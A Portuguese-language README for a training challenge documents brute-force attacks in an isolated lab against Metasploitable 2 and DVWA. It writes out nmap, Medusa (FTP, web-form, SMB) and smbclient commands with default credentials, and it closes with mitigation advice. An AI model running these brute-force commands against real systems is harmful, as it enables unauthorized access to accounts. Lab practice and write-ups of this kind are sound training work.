# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio de código da **DIO**, com o objetivo de simular cenários de ataque de força bruta em ambiente controlado e documentar medidas de prevenção.

> ⚠️ **Aviso:** Todos os testes foram realizados em um laboratório isolado (rede *host-only*), utilizando máquinas virtuais propositalmente vulneráveis (Metasploitable 2 e DVWA). Nenhum sistema de terceiros foi atacado. Técnicas de força bruta nunca devem ser aplicadas sem autorização explícita.

---

## 🎯 Objetivo

Implementar, documentar e compartilhar um projeto prático utilizando **Kali Linux** e a ferramenta **Medusa**, em conjunto com ambientes vulneráveis (**Metasploitable 2** e **DVWA**), simulando:

- Força bruta em **FTP**
- Automação de tentativas em **formulário web (DVWA)**
- **Password spraying** em **SMB** com enumeração de usuários

---

## 🧪 Ambiente utilizado

| Item | Detalhe |
|---|---|
| Hipervisor | VirtualBox |
| Máquina atacante | Kali Linux |
| Máquina alvo | Metasploitable 2 |
| Tipo de rede | Host-only Adapter |
| IP do alvo (Metasploitable 2) | `192.168.56.105` |

---

## 🔍 1. Reconhecimento do alvo

Varredura de portas e serviços ativos no alvo:

```bash
nmap -sV 192.168.56.105
```

**Resultado:** o alvo apresentou diversos serviços abertos e desatualizados, típicos do Metasploitable 2, entre eles:

- **21/tcp** – FTP (vsftpd 2.3.4)
- **22/tcp** – SSH (OpenSSH 4.7p1)
- **23/tcp** – Telnet
- **25/tcp** – SMTP (Postfix)
- **80/tcp** – HTTP (Apache 2.2.8, onde roda o DVWA)
- **139/445/tcp** – Samba (SMB), workgroup WORKGROUP
- **3306/tcp** – MySQL
- **5432/tcp** – PostgreSQL
- **1524/tcp** – *bindshell* (Metasploitable root shell — porta propositalmente vulnerável)

Esse levantamento foi usado para escolher os três vetores de ataque do desafio: **FTP**, **HTTP (formulário DVWA)** e **SMB**.

📸 `images/Nmap-scan.png`

---

## 📝 2. Criação das wordlists

Wordlists simples, criadas apenas para fins didáticos:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > Users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > Pass.txt
```

**Conteúdo usado nos primeiros testes (FTP, web-form e SMB abaixo):**

**Users.txt (versão original)**
```
user, msfadmin, admin, root
```

**Pass.txt (versão original)**
```
123456, msfadmin, qwerty, password
```

> ⚠️ **Problema encontrado:** os arquivos acabaram sendo salvos com os valores separados por **vírgula em uma única linha**, em vez de uma palavra por linha (quebra de linha `\n`). O Medusa espera **um item por linha** em cada wordlist; quando isso não acontece, ele interpreta a linha inteira como **um único usuário/senha**, o que gerou resultados inconsistentes nos testes de FTP e SMB (ver seções abaixo).

**Correção aplicada:**
```bash
printf "user\nmsfadmin\nadmin\nroot\n" > Users.txt
printf "123456\nmsfadmin\nqwerty\npassword\n" > Pass.txt
```

Validação da quebra de linha com `cat -A`:
```bash
cat -A Users.txt
user$
msfadmin$
admin$
root$
```
O `$` ao final de cada linha confirma que agora cada entrada está isolada, como o Medusa espera. Os arquivos corrigidos estão na pasta `wordlists/` deste repositório e devem ser usados em qualquer nova execução dos comandos abaixo.

---

## 🔓 3. Força bruta em FTP (Medusa)

```bash
medusa -h 192.168.56.105 -U Users.txt -P Pass.txt -M ftp
```

**Resultado obtido:** devido ao problema de formatação das wordlists (item 2), o Medusa tratou todo o conteúdo como uma única combinação de usuário/senha (`1 of 1`), não retornando um `ACCOUNT FOUND` real.

Para validar o acesso, foi feito o teste manual direto no serviço FTP:

```bash
ftp 192.168.56.105
Name (192.168.56.105:kali): msfadmin
Password: msfadmin
230 Login successful.
```

**Credencial válida confirmada:** `msfadmin` / `msfadmin`

📸 `images/medusa-ftp.png`

---

## 🌐 4. Ataque ao formulário de login (DVWA)

Acesso à aplicação:
```
http://192.168.56.105/dvwa/login.php
```

Nível de segurança (DVWA Security): `low`

Comando utilizado:

```bash
medusa -h 192.168.56.105 -U Users.txt -P Pass.txt -M web-form
```

> ⚠️ **Problema encontrado:** o comando foi enviado **incompleto**, sem os parâmetros `-m FORM` e `-m FORM-DATA` que informam ao módulo `web-form` qual é o caminho do formulário e quais campos correspondem a usuário/senha. Sem esses parâmetros, o Medusa retornou um `ACCOUNT FOUND` com `[SUCCESS]`, mas esse resultado é um **falso positivo** — ele não validou de fato o login no DVWA, apenas o módulo respondeu "sucesso" por falta de critério de falha configurado.
>
> Isso foi confirmado ao testar manualmente o login com uma credencial fora da wordlist (usuário `kaua`, senha `123`): o DVWA retornou **"Login failed"**, provando que o ataque automatizado não havia de fato validado nenhuma credencial.

**Comando correto que deveria ter sido usado:**
```bash
medusa -h 192.168.56.105 -U Users.txt -P Pass.txt -M web-form \
-m FORM:"/dvwa/login.php" \
-m FORM-DATA:"post?username=&password=&Login=Login" \
-m DENY-SIGNAL:"Login failed"
```

**Validação manual bem-sucedida:** login no DVWA com a credencial padrão conhecida do ambiente (`admin` / `password`), confirmando acesso à aplicação.

📸 `images/Medusa-dvwa.png` — tentativa de brute force incompleta (falso positivo)
📸 `images/ERRO-LOGIN-DVWA.png` — tentativa manual com credencial incorreta (`kaua`/`123`), confirmando que o login realmente valida as credenciais
📸 `images/dvwa-login.png` — acesso validado como `admin`

---

## 🗂️ 5. Enumeração e password spraying em SMB

**5.1. Enumeração de compartilhamentos (shares)**

```bash
smbclient -L //192.168.56.105/ -N
```

**Resultado:**
```
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))

Workgroup       Master
---------       -------
WORKGROUP       METASPLOITABLE
```

📸 `images/shares-enum.png`

**5.2. Tentativa de password spraying com Medusa**

```bash
medusa -h 192.168.56.105 -U Users.txt -P Pass.txt -M smbnt
```

Assim como no FTP, essa tentativa foi afetada pelo problema de formatação das wordlists (item 2), não retornando uma combinação válida isolada.

**5.3. Validação manual do acesso ao share**

Com os shares identificados na etapa 5.1, foi feita a conexão direta a um share existente (`tmp`), usando a credencial já validada no FTP:

```bash
smbclient //192.168.56.105/tmp -U msfadmin
Password for [WORKGROUP\msfadmin]:
Try "help" to get a list of possible commands.
smb: \>
```

**Resultado:** conexão SMB estabelecida com sucesso no share `tmp`, confirmando que a credencial `msfadmin`/`msfadmin` é válida também para o serviço Samba.

📸 `images/smb-enum.png`

---

## 🛡️ 6. Recomendações de mitigação

- Substituir senhas padrão/fracas (como `msfadmin`) por senhas fortes e únicas
- Implementar bloqueio de conta após múltiplas tentativas falhas (ex: `fail2ban`)
- Habilitar autenticação multifator (MFA) sempre que possível
- Desativar serviços desnecessários e desatualizados (FTP anônimo, Samba 3.0.20, Telnet, *bindshell*)
- Restringir e revisar permissões de compartilhamentos SMB, evitando shares com acesso amplo demais (como o `tmp` encontrado)
- Validar sempre o retorno de ferramentas automatizadas de ataque — um `[SUCCESS]` não configurado corretamente pode gerar falsos positivos, como ocorreu no teste do DVWA
- Monitorar e registrar tentativas de login (logs centralizados / SIEM)

---

## 📚 Aprendizados

Durante o desafio, dois erros práticos acabaram sendo os aprendizados mais importantes:

1. **Formatação de wordlists:** usar vírgulas em vez de quebras de linha faz com que o Medusa interprete o arquivo inteiro como uma única credencial, mascarando o verdadeiro resultado do teste. Isso reforçou a importância de **validar o conteúdo dos arquivos de entrada** antes de rodar uma ferramenta de automação.
2. **Falsos positivos em automação:** rodar o módulo `web-form` do Medusa sem configurar corretamente os parâmetros `FORM`, `FORM-DATA` e `DENY-SIGNAL` gerou um resultado de "sucesso" que não correspondia à realidade. Isso mostrou na prática por que toda descoberta de uma ferramenta automatizada deve ser **validada manualmente** antes de ser considerada confiável — o que foi feito com sucesso nos testes de FTP, DVWA e SMB.

Apesar dos erros de configuração, as credenciais `msfadmin` / `msfadmin` foram validadas manualmente com sucesso em dois serviços diferentes (FTP e SMB), e o acesso ao DVWA foi confirmado com a credencial padrão `admin` / `password`.

---

## 🗃️ Estrutura do repositório

```
desafio-forca-bruta/
├── README.md
├── wordlists/
│   ├── Users.txt
│   └── Pass.txt
└── images/
    ├── Nmap-scan.png
    ├── medusa-ftp.png
    ├── Medusa-dvwa.png
    ├── ERRO-LOGIN-DVWA.png
    ├── dvwa-login.png
    ├── shares-enum.png
    └── smb-enum.png
```

---

## 🔗 Referências

- [Kali Linux](https://www.kali.org/)
- [Medusa](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA](https://github.com/digininja/DVWA)
